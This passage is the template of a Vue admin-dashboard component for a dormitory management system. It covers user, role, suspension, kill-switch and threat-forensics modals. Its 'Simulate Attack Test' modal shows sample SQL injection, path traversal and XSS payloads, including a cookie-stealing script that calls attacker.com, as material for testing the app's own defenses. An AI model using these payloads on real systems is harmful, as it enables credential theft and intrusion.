                    <div class="rounded-xl border border-sky-500/20 bg-sky-500/5 p-3.5 space-y-1.5 dark:border-sky-500/10">
                        <div class="flex items-center justify-between">
                            <span class="rounded bg-sky-600 text-white px-1.5 py-0.5 text-[9px] font-bold">GATE 4</span>
                            <span class="text-[10px] text-sky-600 font-bold">SANITIZE</span>
                        </div>
                        <h5 class="font-bold text-slate-900 dark:text-white font-sans text-xs">Input Sanitization</h5>
                        <p class="text-[11px] text-slate-500 dark:text-slate-400 font-sans leading-normal">
                            កាត់ចោល Null-bytes (%00) និង Binary Control Injection ក្នុងទិន្នន័យ Form និង JSON។
                        </p>
                    </div>

                    <div class="rounded-xl border border-rose-500/20 bg-rose-500/5 p-3.5 space-y-1.5 dark:border-rose-500/10">
                        <div class="flex items-center justify-between">
                            <span class="rounded bg-rose-600 text-white px-1.5 py-0.5 text-[9px] font-bold">GATE 5</span>
                            <span class="text-[10px] text-rose-600 font-bold">AUTO-JAIL</span>
                        </div>
                        <h5 class="font-bold text-slate-900 dark:text-white font-sans text-xs">Threat Engine & Strikes</h5>
                        <p class="text-[11px] text-slate-500 dark:text-slate-400 font-sans leading-normal">
                            វិភាគរក SQLi, XSS, Path Traversal, Scanners។ បើឃើញ កត់ត្រា Strike និងកេះ Auto-Ban ភ្លាម។
                        </p>
                    </div>

                    <div class="rounded-xl border border-emerald-500/20 bg-emerald-500/5 p-3.5 space-y-1.5 dark:border-emerald-500/10">
                        <div class="flex items-center justify-between">
                            <span class="rounded bg-emerald-600 text-white px-1.5 py-0.5 text-[9px] font-bold">GATE 6</span>
                            <span class="text-[10px] text-emerald-600 font-bold">RBAC AUTH</span>
                        </div>
                        <h5 class="font-bold text-slate-900 dark:text-white font-sans text-xs">Controller Isolation</h5>
                        <p class="text-[11px] text-slate-500 dark:text-slate-400 font-sans leading-normal">
                            សំណើស្អាត 100% ត្រូវបានអនុញ្ញាតឱ្យហោះចូល Controller និង Database ដើម្បីដំណើរការទិន្នន័យ។
                        </p>
                    </div>

                    <div class="rounded-xl border border-purple-500/20 bg-purple-500/5 p-3.5 space-y-1.5 dark:border-purple-500/10">
                        <div class="flex items-center justify-between">
                            <span class="rounded bg-purple-600 text-white px-1.5 py-0.5 text-[9px] font-bold">GATE 7</span>
                            <span class="text-[10px] text-purple-600 font-bold">HEADERS</span>
                        </div>
                        <h5 class="font-bold text-slate-900 dark:text-white font-sans text-xs">Security HTTP Headers</h5>
                        <p class="text-[11px] text-slate-500 dark:text-slate-400 font-sans leading-normal">
                            បង្កប់ X-Frame-Options: DENY, nosniff, Referrer-Policy លើ Response ត្រឡប់ទៅ Client។
                        </p>
                    </div>

                    <div class="rounded-xl border border-indigo-500/20 bg-indigo-500/5 p-3.5 space-y-1.5 dark:border-indigo-500/10">
                        <div class="flex items-center justify-between">
                            <span class="rounded bg-indigo-600 text-white px-1.5 py-0.5 text-[9px] font-bold">GATE 8</span>
                            <span class="text-[10px] text-indigo-600 font-bold">FORENSICS</span>
                        </div>
                        <h5 class="font-bold text-slate-900 dark:text-white font-sans text-xs">Audit Logging & Forensics</h5>
                        <p class="text-[11px] text-slate-500 dark:text-slate-400 font-sans leading-normal">
                            កត់ត្រាទុកក្នុង Audit Trail រួមមាន Actor, Action, IP, User Agent, និង Payload សម្រាប់សវនកម្ម។
                        </p>
                    </div>
                </div>
            </div>
        </div>
        ─────────────────────────────────────────────────────────────────── -->
        <AppModal
            :open="showCreateModal"
            title="Create New User Account"
            subtitle="Developer tool to register an account with any role immediately."
            size="md"
            @close="showCreateModal = false"
        >
            <form id="create-user-form" class="space-y-4" @submit.prevent="submitCreateUser">
                <div>
                    <label class="label">Full Name</label>
                    <input
                        v-model="createForm.name"
                        type="text"
                        required
                        class="input"
                        placeholder="e.g. John Developer"
                    />
                </div>

                <div>
                    <label class="label">Email Address</label>
                    <input
                        v-model="createForm.email"
                        type="email"
                        required
                        class="input"
                        placeholder="e.g. dev@gscdorm.com"
                    />
                </div>

                <div>
                    <label class="label">System Role</label>
                    <AppSelect v-model="createForm.role" class="input">
                        <option value="super_admin">Super Admin (Universal Root)</option>
                        <option value="admin">Administrator (Office Manager)</option>
                        <option value="leader">Floor Leader (Supervisor)</option>
                        <option value="student">Student (Resident)</option>
                    </AppSelect>
                </div>

                <div>
                    <label class="label">Password</label>
                    <div class="relative">
                        <input
                            v-model="createForm.password"
                            type="text"
                            required
                            minlength="6"
                            class="input pr-20 font-mono text-xs"
                            placeholder="Min 6 characters"
                        />
                        <button
                            type="button"
                            class="absolute right-2 top-1/2 -translate-y-1/2 btn btn-ghost btn-xs text-brand-600"
                            @click="createForm.password = generateRandomPassword()"
                        >
                            Generate
                        </button>
                    </div>
                </div>

                <div>
                    <label class="label">Phone Number (optional)</label>
                    <input
                        v-model="createForm.phone"
                        type="text"
                        class="input"
                        placeholder="+855 12 345 678"
                    />
                </div>

                <p v-if="modalError" class="text-xs font-semibold text-rose-600">{{ modalError }}</p>
            </form>

            <template #footer>
                <button type="button" class="btn btn-secondary" @click="showCreateModal = false">Cancel</button>
                <button
                    type="submit"
                    form="create-user-form"
                    class="btn btn-primary bg-rose-600 hover:bg-rose-500 border-none text-white"
                    :disabled="modalSaving"
                >
                    {{ modalSaving ? 'Creating…' : 'Create Account' }}
                </button>
            </template>
        </AppModal>

        <!-- ───────────────────────────────────────────────────────────────────
             MODAL: CHANGE ROLE
        ─────────────────────────────────────────────────────────────────── -->
        <AppModal
            :open="showRoleModal"
            title="Change User Role"
            :subtitle="selectedUser ? `Modifying privileges for ${selectedUser.name} (${selectedUser.email})` : ''"
            size="sm"
            @close="showRoleModal = false"
        >
            <div v-if="selectedUser" class="space-y-4">
                <div class="rounded-xl border border-amber-500/20 bg-amber-500/5 p-3 text-xs text-amber-800 dark:text-amber-300">
                    <p class="font-bold">Privilege Escalation Notice</p>
                    <p class="mt-0.5 leading-relaxed">
                        Changing a role grants immediate access to that role's backend permissions and UI dashboards.
                    </p>
                </div>

                <div>
                    <label class="label">Select New Role</label>
                    <div class="space-y-2">
                        <label
                            v-for="r in roleOptions.filter(x => x.value)"
                            :key="r.value"
                            class="flex cursor-pointer items-center justify-between rounded-xl border p-3 transition"
                            :class="targetRole === r.value ? 'border-brand-500 bg-brand-50/30 dark:bg-brand-950/20' : 'border-slate-200 dark:border-white/10'"
                        >
                            <div class="flex items-center gap-3">
                                <input
                                    v-model="targetRole"
                                    type="radio"
                                    name="user_role"
                                    :value="r.value"
                                    class="text-brand-600"
                                />
                                <div>
                                    <p class="text-sm font-semibold text-slate-800 dark:text-slate-100">{{ r.label }}</p>
                                    <p class="text-xs text-slate-400">{{ r.description }}</p>
                                </div>
                            </div>
                            <span class="badge" :class="roleBadgeClasses(r.value)">{{ r.value }}</span>
                        </label>
                    </div>
                </div>

                <p v-if="modalError" class="text-xs font-semibold text-rose-600">{{ modalError }}</p>
            </div>

            <template #footer>
                <button type="button" class="btn btn-secondary" @click="showRoleModal = false">Cancel</button>
                <button
                    type="button"
                    class="btn btn-primary"
                    :disabled="modalSaving || targetRole === selectedUser?.role"
                    @click="submitUpdateRole"
                >
                    {{ modalSaving ? 'Saving…' : 'Save Role' }}
                </button>
            </template>
        </AppModal>

        <!-- ───────────────────────────────────────────────────────────────────
             MODAL: RESET PASSWORD
        ─────────────────────────────────────────────────────────────────── -->
        <AppModal
            :open="showPasswordModal"
            title="Reset User Password"
            :subtitle="selectedUser ? `Set a new password for ${selectedUser.name}` : ''"
            size="sm"
            @close="showPasswordModal = false"
        >
            <div v-if="selectedUser" class="space-y-4">
                <p class="text-xs text-slate-500">
                    As a Developer Super Admin, you can overwrite any user's password directly without an email reset token.
                </p>

                <div>
                    <label class="label">New Password</label>
                    <div class="relative">
                        <input
                            v-model="newPassword"
                            type="text"
                            required
                            minlength="6"
                            class="input pr-20 font-mono text-xs"
                            placeholder="Enter new password"
                        />
                        <button
                            type="button"
                            class="absolute right-2 top-1/2 -translate-y-1/2 btn btn-ghost btn-xs text-brand-600"
                            @click="newPassword = generateRandomPassword()"
                        >
                            Generate
                        </button>
                    </div>
                </div>

                <p v-if="modalError" class="text-xs font-semibold text-rose-600">{{ modalError }}</p>
            </div>

            <template #footer>
                <button type="button" class="btn btn-secondary" @click="showPasswordModal = false">Cancel</button>
                <button
                    type="button"
                    class="btn btn-primary bg-amber-600 hover:bg-amber-500 border-none text-white"
                    :disabled="modalSaving || !newPassword || newPassword.length < 6"
                    @click="submitResetPassword"
                >
                    {{ modalSaving ? 'Resetting…' : 'Confirm Password Reset' }}
                </button>
            </template>
        </AppModal>

        <!-- ───────────────────────────────────────────────────────────────────
             MODAL: EDIT USER DETAILS
        ─────────────────────────────────────────────────────────────────── -->
        <AppModal
            :open="showEditModal"
            title="Edit User Details"
            :subtitle="selectedUser ? `Updating ${selectedUser.name}` : ''"
            size="md"
            @close="showEditModal = false"
        >
            <form id="edit-user-form" class="space-y-4" @submit.prevent="submitEditUser">
                <div>
                    <label class="label">Full Name</label>
                    <input v-model="editForm.name" type="text" required class="input" />
                </div>

                <div>
                    <label class="label">Email Address</label>
                    <input v-model="editForm.email" type="email" required class="input" />
                </div>

                <div>
                    <label class="label">Phone Number</label>
                    <input v-model="editForm.phone" type="text" class="input" />
                </div>

                <div>
                    <label class="label">Role</label>
                    <AppSelect v-model="editForm.role" class="input">
                        <option value="super_admin">Super Admin</option>
                        <option value="admin">Administrator</option>
                        <option value="leader">Floor Leader</option>
                        <option value="student">Student</option>
                    </AppSelect>
                </div>

                <p v-if="modalError" class="text-xs font-semibold text-rose-600">{{ modalError }}</p>
            </form>

            <template #footer>
                <button type="button" class="btn btn-secondary" @click="showEditModal = false">Cancel</button>
                <button
                    type="submit"
                    form="edit-user-form"
                    class="btn btn-primary"
                    :disabled="modalSaving"
                >
                    {{ modalSaving ? 'Saving…' : 'Save Changes' }}
                </button>
            </template>
        </AppModal>

        <!-- ───────────────────────────────────────────────────────────────────
             MODAL: TEMPORARILY SUSPEND USER ACCOUNT
        ─────────────────────────────────────────────────────────────────── -->
        <AppModal
            :open="showSuspendModal"
            title="បិទគណនីជាបណ្ដោះអាសន្ន (Temporary Account Suspension)"
            :subtitle="selectedUser ? `ផ្អាកការចូលប្រើប្រាស់របស់ ${selectedUser.name} (${selectedUser.email})` : ''"
            size="md"
            @close="showSuspendModal = false"
        >
            <div v-if="selectedUser" class="space-y-4">
                <div class="rounded-xl border border-rose-500/25 bg-rose-500/5 p-3.5 text-xs text-rose-900 dark:border-rose-500/30 dark:bg-rose-950/20 dark:text-rose-200">
                    <div class="flex items-start gap-2.5">
                        <AlertTriangle class="h-4 w-4 text-rose-600 shrink-0 mt-0.5" />
                        <div>
                            <p class="font-bold text-rose-700 dark:text-rose-300">
                                ការព្រមាន៖ គណនីនឹងមិនអាច Login បានទេអំឡុងពេលផ្អាក
                            </p>
                            <p class="mt-0.5 leading-relaxed text-slate-600 dark:text-slate-300">
                                User នឹងត្រូវបាន log out ចេញពីគ្រប់ session ភ្លាមៗ។ នៅពេលព្យាយាម Login ពួកគាត់នឹងឃើញមូលហេតុ និងពេលវេលាដែលគណនីនឹងត្រូវបើកដំណើរការឡើងវិញ។
                            </p>
                        </div>
                    </div>
                </div>

                <!-- Duration presets -->
                <div>
                    <label class="label">រយៈពេលផ្អាក (Suspension Duration)</label>
                    <div class="grid grid-cols-2 gap-2 sm:grid-cols-5">
                        <button
                            v-for="preset in durationPresets"
                            :key="preset.key"
                            type="button"
                            class="rounded-xl border px-2.5 py-2 text-xs font-semibold transition text-center"
                            :class="suspendForm.presetKey === preset.key ? 'border-rose-500 bg-rose-50 text-rose-700 dark:bg-rose-950/40 dark:text-rose-300' : 'border-slate-200 text-slate-600 hover:border-slate-300 dark:border-white/10 dark:text-slate-300'"
                            @click="selectDurationPreset(preset)"
                        >
                            {{ preset.label }}
                        </button>
                    </div>
                </div>

                <!-- Custom Datetime -->
                <div>
                    <label class="label">កាលបរិច្ឆេទ & ម៉ោងបើកដំណើរការឡើងវិញ (Reopen Date & Time)</label>
                    <div class="relative">
                        <input
                            v-model="suspendForm.until"
                            type="datetime-local"
                            required
                            class="input"
                            @input="suspendForm.presetKey = 'custom'"
                        />
                    </div>
                    <p class="mt-1 text-[11px] text-slate-400">
                        គណនីនឹងបើកដំណើរការដោយស្វ័យប្រវត្តិនៅពេលដល់ម៉ោងកំណត់នេះ។
                    </p>
                </div>

                <!-- Reason presets and text -->
                <div>
                    <label class="label">មូលហេតុនៃការផ្អាក (Suspension Reason)</label>
                    <div class="mb-2 flex flex-wrap gap-1.5">
                        <button
                            v-for="(r, idx) in reasonPresets"
                            :key="idx"
                            type="button"
                            class="rounded-lg border border-slate-200 bg-slate-50 px-2.5 py-1 text-[11px] font-medium text-slate-600 transition hover:bg-slate-100 dark:border-white/10 dark:bg-white/5 dark:text-slate-300"
                            @click="suspendForm.reason = r"
                        >
                            {{ r.split('(')[0].trim() }}
                        </button>
                    </div>
                    <textarea
                        v-model="suspendForm.reason"
                        rows="3"
                        required
                        class="input leading-relaxed"
                        placeholder="បញ្ចូលមូលហេតុច្បាស់លាស់ដើម្បីឱ្យ User បានដឹងពេលព្យាយាម Login..."
                    />
                </div>

                <!-- Live Preview of what the user will see -->
                <div>
                    <label class="label">ទិដ្ឋភាពដែល User នឹងឃើញ (Login Block Preview)</label>
                    <div class="rounded-xl border border-amber-300 bg-amber-50/80 p-3 text-xs text-amber-950 dark:border-amber-500/30 dark:bg-amber-950/30 dark:text-amber-200">
                        <div class="flex items-center gap-1.5 font-bold text-amber-900 dark:text-amber-200">
                            <ShieldAlert class="h-4 w-4" />
                            <span>គណនីត្រូវបានផ្អាកជាបណ្ដោះអាសន្ន</span>
                        </div>
                        <p class="mt-1 text-slate-600 dark:text-slate-300">
                            មូលហេតុ៖ <span class="font-semibold text-rose-600 dark:text-rose-400">{{ suspendForm.reason || '(មិនទាន់បានបញ្ចូល)' }}</span>
                        </p>
                        <p class="mt-0.5 text-slate-600 dark:text-slate-300">
                            ពេលវេលាបើកវិញ៖ <span class="font-semibold text-emerald-700 dark:text-emerald-400">{{ formatDateTime(suspendForm.until) }}</span>
                        </p>
                    </div>
                </div>

                <p v-if="modalError" class="text-xs font-semibold text-rose-600">{{ modalError }}</p>
            </div>

            <template #footer>
                <button type="button" class="btn btn-secondary" @click="showSuspendModal = false">Cancel</button>
                <button
                    type="button"
                    class="btn btn-primary bg-rose-600 hover:bg-rose-500 border-none text-white shadow-sm"
                    :disabled="modalSaving || !suspendForm.reason || !suspendForm.until"
                    @click="submitSuspendUser"
                >
                    {{ modalSaving ? 'ផ្អាកដំណើរការ…' : 'បញ្ជាក់ការបិទបណ្ដោះអាសន្ន' }}
                </button>
            </template>
        </AppModal>
        <!-- ───────────────────────────────────────────────────────────────────
             MODAL: EDIT FEATURE MESSAGE & SETTINGS
        ─────────────────────────────────────────────────────────────────── -->
        <AppModal
            :open="showEditFeatureModal"
            title="Edit Function Configuration"
            :subtitle="editingFeature ? `Adjust settings for ${editingFeature.name}` : ''"
            size="md"
            @close="showEditFeatureModal = false"
        >
            <div v-if="editingFeature" class="space-y-4">
                <div>
                    <label class="label">Feature Display Name</label>
                    <input
                        v-model="editFeatureForm.name"
                        type="text"
                        required
                        class="input"
                    />
                </div>

                <div>
                    <label class="label">សារជូនដំណឹងពេលបិទ (Blocked / Maintenance Message)</label>
                    <textarea
                        v-model="editFeatureForm.disabled_message"
                        rows="3"
                        required
                        class="input leading-relaxed"
                        placeholder="បញ្ចូលសារដែល User នឹងឃើញនៅពេល Route នេះត្រូវបានបិទ (HTTP 503)..."
                    />
                    <p class="mt-1 text-[11px] text-slate-400">
                        សារនេះនឹងត្រូវបានផ្ញើត្រឡប់ទៅ Frontend ឬ API Caller ពេលមុខងារនេះត្រូវបាន Kill។
                    </p>
                </div>

                <!-- Protected Routes Preview -->
                <div>
                    <label class="label">Protected API Route Patterns</label>
                    <div class="flex flex-wrap gap-1.5 p-3 rounded-xl bg-slate-50 dark:bg-white/5 border border-slate-200 dark:border-white/10">
                        <code
                            v-for="(pat, idx) in editingFeature.routes"
                            :key="idx"
                            class="rounded bg-white dark:bg-surface-dark px-2 py-1 font-mono text-[11px] text-brand-600 dark:text-brand-400 border border-slate-200 dark:border-white/10"
                        >
                            {{ pat }}
                        </code>
                    </div>
                </div>

                <p v-if="modalError" class="text-xs font-semibold text-rose-600">{{ modalError }}</p>
            </div>

            <template #footer>
                <button type="button" class="btn btn-secondary" @click="showEditFeatureModal = false">Cancel</button>
                <button
                    type="button"
                    class="btn btn-primary"
                    :disabled="modalSaving || !editFeatureForm.name"
                    @click="submitUpdateFeature"
                >
                    {{ modalSaving ? 'Saving…' : 'Save Changes' }}
                </button>
            </template>
        </AppModal>

        <!-- ───────────────────────────────────────────────────────────────────
             MODAL: ADD CUSTOM ROUTE KILL-SWITCH RULE
        ─────────────────────────────────────────────────────────────────── -->
        <AppModal
            :open="showAddRuleModal"
            title="បន្ថែម Custom Route Kill-Switch Rule"
            subtitle="បិទ Route ឬ URL Endpoint ណាមួយទៅកាន់គ្រប់ User ដោយផ្ទាល់"
            size="md"
            @close="showAddRuleModal = false"
        >
            <div class="space-y-4">
                <div>
                    <label class="label">Rule Name (ឈ្មោះសម្គាល់)</label>
                    <input
                        v-model="newRuleForm.name"
                        type="text"
                        required
                        class="input"
                        placeholder="ឧ. បិទការកក់បន្ទប់ថ្មី (Block New Room Bookings)"
                    />
                </div>

                <div>
                    <label class="label">Route URL Pattern (ផ្លូវ API)</label>
                    <input
                        v-model="newRuleForm.pattern"
                        type="text"
                        required
                        class="input font-mono text-xs"
                        placeholder="api/rooms/*/book ឬ api/reports/export*"
                    />
                    <p class="mt-1 text-[11px] text-slate-400">
                        ប្រើសញ្ញា <code class="font-bold text-rose-500">*</code> ជា wildcard (ឧទាហរណ៍៖ <code class="font-mono">api/rooms/*</code> ឬ <code class="font-mono">api/invoices/*/pay</code>)។
                    </p>
                </div>

                <div>
                    <label class="label">HTTP Method</label>
                    <AppSelect v-model="newRuleForm.method" class="input">
                        <option value="ALL">ALL (GET, POST, PUT, DELETE, PATCH)</option>
                        <option value="GET">GET Only</option>
                        <option value="POST">POST Only</option>
                        <option value="PUT">PUT Only</option>
                        <option value="DELETE">DELETE Only</option>
                    </AppSelect>
                </div>

                <div>
                    <label class="label">សារជូនដំណឹងពេលបិទ (Blocked Reason Message)</label>
                    <textarea
                        v-model="newRuleForm.disabled_message"
                        rows="3"
                        required
                        class="input leading-relaxed"
                        placeholder="មុខងារនេះត្រូវបានបិទដំណើរការជាបណ្ដោះអាសន្នដោយ Super Admin..."
                    />
                </div>

                <p v-if="modalError" class="text-xs font-semibold text-rose-600">{{ modalError }}</p>
            </div>

            <template #footer>
                <button type="button" class="btn btn-secondary" @click="showAddRuleModal = false">Cancel</button>
                <button
                    type="button"
                    class="btn btn-primary bg-rose-600 hover:bg-rose-500 border-none text-white shadow-sm"
                    :disabled="modalSaving || !newRuleForm.name || !newRuleForm.pattern"
                    @click="submitAddCustomRule"
                >
                    {{ modalSaving ? 'Saving…' : 'បង្កើត Kill-Switch Rule' }}
                </button>
            </template>
        </AppModal>

        <!-- ───────────────────────────────────────────────────────────────────
             MODAL: CYBER ATTACK FORENSIC ANALYSIS & HOW IT WORKS
        ─────────────────────────────────────────────────────────────────── -->
        <AppModal
            :open="showThreatModal"
            title="ការវិភាគស៊ីជម្រៅពីការវាយប្រហារ (Attack Deep Analysis)"
            subtitle="ការបកស្រាយលម្អិតពីរបៀបវាយប្រហារ ផលប៉ះពាល់ និងវិធានការការពាររបស់ GSCDorm"
            size="lg"
            @close="showThreatModal = false"
        >
            <div v-if="selectedThreat" class="space-y-4 text-xs">
                <!-- Threat Overview Banner -->
                <div
                    class="rounded-2xl border p-4"
                    :class="selectedThreat.severity === 'critical' ? 'border-rose-500/40 bg-rose-500/10' : 'border-amber-500/40 bg-amber-500/10'"
                >
                    <div class="flex flex-wrap items-center justify-between gap-2">
                        <div class="flex items-center gap-2">
                            <span class="rounded-lg px-2.5 py-1 font-mono text-xs font-black uppercase tracking-wider border shadow-xs" :class="getAttackBadgeClass(selectedThreat.attack_type)">
                                {{ selectedThreat.attack_type }}
                            </span>
                            <span class="badge text-[10px] font-black uppercase" :class="selectedThreat.severity === 'critical' ? 'badge-rose animate-pulse' : 'badge-slate'">
                                {{ selectedThreat.severity }} SEVERITY
                            </span>
                            <span class="rounded-full bg-emerald-500/20 text-emerald-700 dark:text-emerald-300 px-2.5 py-0.5 text-[10px] font-bold border border-emerald-500/30">
                                🛡️ NEUTRALIZED & BLOCKED (403)
                            </span>
                        </div>
                        <span class="font-mono text-slate-500 text-[11px]">
                            Incident #{{ selectedThreat.id }} • {{ timeAgo(selectedThreat.created_at) }}
                        </span>
                    </div>

                    <!-- Target Endpoint -->
                    <div class="mt-3 flex items-center gap-2 font-mono text-xs text-slate-800 dark:text-slate-200">
                        <span class="rounded bg-slate-900 px-2 py-0.5 font-bold text-rose-400">{{ selectedThreat.method }}</span>
                        <span class="truncate font-medium">{{ selectedThreat.url ? selectedThreat.url.replace(/^https?:\/\/[^\/]+/, '') : '—' }}</span>
                    </div>
                </div>

                <!-- 1. Attack Vector & Malicious Payload Code Box -->
                <div class="space-y-1.5">
                    <div class="flex items-center justify-between">
                        <label class="font-bold text-slate-900 dark:text-white flex items-center gap-1.5">
                            <Code2 class="h-4 w-4 text-rose-500" />
                            កូដវាយប្រហារដែលបានចាប់បាន (Captured Malicious Payload):
                        </label>
                        <button
                            type="button"
                            class="btn btn-ghost btn-xs text-slate-500 hover:text-slate-900 dark:hover:text-white"
                            @click="copyToClipboard(selectedThreat.attack_payload)"
                        >
                            <Copy class="h-3 w-3 mr-1" />
                            Copy Payload
                        </button>
                    </div>
                    <div class="rounded-2xl border border-slate-800 bg-slate-950 p-4 font-mono text-xs shadow-inner">
                        <div class="text-[11px] text-slate-400 pb-2 border-b border-slate-800 flex items-center justify-between">
                            <span>Target Vector: <strong class="text-rose-400">{{ selectedThreat.attack_vector || 'Incoming Payload' }}</strong></span>
                            <span class="text-slate-500">HTTP Status: 403 Forbidden</span>
                        </div>
                        <pre class="mt-2.5 font-bold text-rose-400 whitespace-pre-wrap break-all leading-relaxed select-all">{{ selectedThreat.attack_payload || selectedThreat.description }}</pre>
                    </div>
                </div>

                <!-- 2. How the Attack Works (របៀបនៃការវាយប្រហារ) -->
                <div class="rounded-2xl border border-amber-500/30 bg-amber-500/5 p-4 dark:bg-amber-950/20 space-y-2">
                    <h4 class="font-bold text-sm text-amber-800 dark:text-amber-300 flex items-center gap-2">
                        <Flame class="h-4 w-4 text-amber-500" />
                        របៀបនៃការវាយប្រហារ (How the Attack Works & Mechanism)
                    </h4>
                    <p class="text-xs leading-relaxed text-slate-700 dark:text-slate-200 font-medium whitespace-pre-wrap">
                        {{ selectedThreat.attack_explanation || 'ការវាយប្រហារត្រូវបានកំណត់អត្តសញ្ញាណតាមរយៈ Signature Pattern Matching។' }}
                    </p>
                </div>

                <!-- 3. Mitigation & Defense Applied -->
                <div class="rounded-2xl border border-emerald-500/30 bg-emerald-500/5 p-4 dark:bg-emerald-950/20 space-y-2">
                    <h4 class="font-bold text-sm text-emerald-800 dark:text-emerald-300 flex items-center gap-2">
                        <ShieldCheck class="h-4 w-4 text-emerald-500" />
                        ដំណោះស្រាយ & យន្តការការពាររបស់ GSCDorm (Defense & Mitigation)
                    </h4>
                    <p class="text-xs leading-relaxed text-slate-700 dark:text-slate-200 font-medium whitespace-pre-wrap">
                        {{ selectedThreat.mitigation || 'សំណើត្រូវបានទប់ស្កាត់ដោយស្វ័យប្រវត្តិតាមរយៈ Security Shield Middleware (HTTP 403 Forbidden)។' }}
                    </p>
                </div>

                <!-- 4. Attacker Context & Metadata Grid -->
                <div class="rounded-2xl border border-slate-200 bg-slate-50 p-4 dark:border-white/10 dark:bg-white/5 space-y-2">
                    <h4 class="font-bold text-xs uppercase tracking-wider text-slate-500 dark:text-slate-400">
                        ព័ត៌មានប្រភពដើមនៃការវាយប្រហារ (Attacker Context)
                    </h4>
                    <div class="grid grid-cols-1 sm:grid-cols-2 gap-3 text-xs">
                        <div>
                            <span class="text-slate-400">IP Address:</span>
                            <p class="font-mono font-bold text-slate-800 dark:text-slate-200">{{ selectedThreat.ip_address || '—' }}</p>
                        </div>
                        <div>
                            <span class="text-slate-400">Actor / User Account:</span>
                            <p class="font-bold text-slate-800 dark:text-slate-200">
                                {{ selectedThreat.user_name || 'Anonymous Attacker' }}
                                <span class="badge text-[9px] uppercase ml-1" :class="getRoleBadgeClass(selectedThreat.role)">{{ selectedThreat.role }}</span>
                            </p>
                        </div>
                        <div class="sm:col-span-2">
                            <span class="text-slate-400">User Agent:</span>
                            <p class="font-mono text-[11px] text-slate-700 dark:text-slate-300 break-all">{{ selectedThreat.user_agent || '—' }}</p>
                        </div>
                        <div>
                            <span class="text-slate-400">Timestamp:</span>
                            <p class="font-mono text-slate-700 dark:text-slate-300">{{ formatDateTime(selectedThreat.created_at) }}</p>
                        </div>
                        <div>
                            <span class="text-slate-400">Action Name:</span>
                            <p class="font-mono text-rose-600 dark:text-rose-400 font-semibold">{{ selectedThreat.action }}</p>
                        </div>
                    </div>
                </div>
            </div>

            <template #footer>
                <button type="button" class="btn btn-secondary" @click="showThreatModal = false">Close</button>
            </template>
        </AppModal>

        <!-- ───────────────────────────────────────────────────────────────────
             MODAL: SIMULATE ATTACK TEST
        ─────────────────────────────────────────────────────────────────── -->
        <AppModal
            :open="showSimulateModal"
            title="សាកល្បងកេះការវាយប្រហារ (Simulate Attack Test)"
            subtitle="ជ្រើសរើសប្រភេទនៃការវាយប្រហារ ដើម្បីតេស្តប្រព័ន្ធ Security Shield និងមើលការវិភាគផ្ទាល់"
            size="md"
            @close="showSimulateModal = false"
        >
            <div class="space-y-4 text-xs">
                <div class="rounded-xl border border-amber-500/30 bg-amber-500/10 p-3 text-amber-800 dark:text-amber-200 flex items-start gap-2">
                    <Info class="h-4 w-4 shrink-0 mt-0.5" />
                    <p>
                        មុខងារនេះមានសុវត្ថិភាព 100% សម្រាប់ Developer Super Admin ក្នុងការសាកល្បង (Test Simulation) ថាតើប្រព័ន្ធការពារដំណើរការ និងចាប់បានបែបណា រួចបង្ហាញការបកស្រាយពីរបៀបវាយប្រហារភ្លាមៗ។
                    </p>
                </div>

                <div>
                    <label class="label font-bold">ជ្រើសរើសប្រភេទនៃការវាយប្រហារ (Select Threat Scenario):</label>
                    <AppSelect v-model="simulateType" class="input font-semibold text-xs">
                        <option value="SQL_INJECTION">1. SQL Injection (SQLi) - UNION SELECT / Database Extraction</option>
                        <option value="XSS">2. Cross-Site Scripting (XSS) - Stored Token Theft Script</option>
                        <option value="PATH_TRAVERSAL">3. Path Traversal / LFI - Dot-Dot-Slash to /.env</option>
                        <option value="BRUTE_FORCE">4. Brute Force Login Attack - Rapid Credential Stuffing</option>
                        <option value="MALICIOUS_SCANNER">5. Malicious Vulnerability Scanner - sqlmap/1.8#stable Probe</option>
                    </AppSelect>
                </div>

                <!-- Simulation Preview Box -->
                <div class="rounded-2xl border border-slate-200 bg-slate-50 p-4 dark:border-white/10 dark:bg-white/5 space-y-2">
                    <span class="text-[11px] font-bold text-slate-500 dark:text-slate-400 uppercase tracking-wider">Payload Preview:</span>
                    <div class="rounded-xl bg-slate-900 p-3 font-mono text-xs text-rose-300">
                        <span v-if="simulateType === 'SQL_INJECTION'">105' OR '1'='1' UNION SELECT 1,email,password,4,5,6 FROM users--</span>
                        <span v-else-if="simulateType === 'XSS'">&lt;script&gt;fetch('http://attacker.com/steal?cookie='+document.cookie)&lt;/script&gt;</span>
                        <span v-else-if="simulateType === 'PATH_TRAVERSAL'">../../../../var/www/dormpay/.env</span>
                        <span v-else-if="simulateType === 'BRUTE_FORCE'">10 rapid failed login attempts under 30 seconds</span>
                        <span v-else-if="simulateType === 'MALICIOUS_SCANNER'">sqlmap/1.8#stable (automated vulnerability scanner)</span>
                    </div>
                </div>
            </div>

            <template #footer>
                <button type="button" class="btn btn-secondary" @click="showSimulateModal = false">Cancel</button>
                <button
                    type="button"
                    class="btn btn-primary bg-gradient-to-r from-amber-600 to-rose-600 hover:from-amber-500 hover:to-rose-500 text-white border-none font-bold shadow-md shadow-amber-600/20"
                    :disabled="simulateRunning"
                    @click="runSimulateAttack"
                >
                    <Play class="h-3.5 w-3.5 fill-current" :class="{ 'animate-spin': simulateRunning }" />
                    {{ simulateRunning ? 'Running Simulation…' : 'កេះការវាយប្រហារសាកល្បង (Run Simulation)' }}
                </button>
            </template>
        </AppModal>

        <!-- ───────────────────────────────────────────────────────────────────
             MODAL: CLEAR LOGS
        ─────────────────────────────────────────────────────────────────── -->
        <AppModal
            :open="showClearLogsModal"
            title="Clear System Audit Logs"
            subtitle="ជម្រះកំណត់ត្រាសវនកម្មដើម្បីកាត់បន្ថយទំហំ Database"
            size="sm"
            @close="showClearLogsModal = false"
        >
            <div class="space-y-4 text-xs">
                <label class="flex items-center gap-2 cursor-pointer p-3 rounded-xl border border-slate-200 dark:border-white/10 hover:bg-slate-50 dark:hover:bg-white/5">
                    <input
                        v-model="clearLogsForm.keep_attacks"
                        type="checkbox"
                        class="rounded text-brand-600 focus:ring-brand-500 h-4 w-4"
                    />
                    <div>
                        <span class="font-bold text-slate-900 dark:text-white">រក្សាទុកកំណត់ត្រាការវាយប្រហារ (Keep Attack Records)</span>
                        <p class="text-[11px] text-slate-500 dark:text-slate-400">កុំលុប Attack & Threat Logs ទុកសម្រាប់វិភាគសុវត្ថិភាព។</p>
                    </div>
                </label>

                <div>
                    <label class="label">លុបកំណត់ត្រាចាស់ជាង (Retention Days):</label>
